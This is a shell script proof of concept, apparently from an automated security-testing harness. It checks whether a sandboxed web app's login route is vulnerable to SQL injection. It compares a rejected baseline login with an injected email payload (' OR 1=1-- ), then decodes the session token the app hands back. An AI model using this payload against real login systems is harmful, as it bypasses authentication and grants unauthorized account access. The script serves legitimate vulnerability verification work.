#!/bin/sh
# G22 / A05: raw SQL with string interpolation of untrusted input in sequelize.query.
# login (routes/login.ts:14) builds:
#   SELECT * FROM Users WHERE email = '${req.body.email||''}' AND password = '${hash(..)}' AND deletedAt IS NULL
# with { plain: true }. Injecting the email terminates the string literal and comments out
# the rest ( -- ), so the password / deletedAt predicates are discarded and the first row is
# returned and authorized — authentication bypass without any valid credential.
# search (routes/search.ts:12-14) interpolates req.query.q into a LIKE clause the same way.
#
# This PoC proves the login sink: a baseline with bogus credentials is rejected (401), while
# the same request with an injected email ( ' OR 1=1-- ) returns a real session token.
#
# exit 0 = injected email yields an authentication token while the baseline is rejected 401
# exit 3 = injection rejected (defense held / parameterized)
# exit 2 = preparation failure
# other  = broken
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
command -v curl >/dev/null 2>&1 || { echo "prep: curl missing"; exit 2; }
command -v jq   >/dev/null 2>&1 || { echo "prep: jq missing"; exit 2; }

# Baseline: a non-existent user with a wrong password must NOT authenticate.
base_body='{"email":"nobody-xyz@sandbox.test","password":"wrong-password"}'
base_resp=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' --data "$base_body") \
  || { echo "prep: baseline curl failed"; exit 2; }

echo "REQUEST  [baseline] POST $BASE/rest/user/login  body=$base_body"
echo "RESPONSE [baseline] HTTP $base_resp"

# Attack: inject into the email field. No valid email or password is supplied.
atk_body='{"email":"'"'"' OR 1=1-- ","password":"anything"}'
atk_resp=$(curl -s -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' --data "$atk_body") \
  || { echo "prep: attack curl failed"; exit 2; }

echo "REQUEST  [inject]   POST $BASE/rest/user/login  body=$atk_body"
echo "RESPONSE [inject]   $atk_resp"

token=$(printf '%s' "$atk_resp" | jq -r '.authentication.token // empty' 2>/dev/null)

if [ "$base_resp" = "401" ] && [ -n "$token" ]; then
  # Decode the JWT payload to show which identity was handed out.
  pl=$(printf '%s' "$token" | cut -d. -f2)
  case $(( ${#pl} % 4 )) in 2) pl="${pl}==";; 3) pl="${pl}=";; esac
  json=$(printf '%s' "$pl" | tr '_-' '/+' | base64 -d 2>/dev/null)
  echo "JWT PAYLOAD (granted identity): $json"
  echo "VULNERABLE: SQL injection in the login email field bypasses authentication (no valid credential) and returns a session token — raw interpolated sequelize.query (routes/login.ts:14)."
  exit 0
fi

if [ -z "$token" ]; then
  echo "defense held: injected email did not yield a token"
  exit 3
fi
echo "unexpected: baseline=$base_resp token_present=$([ -n "$token" ] && echo yes || echo no)"
exit 1
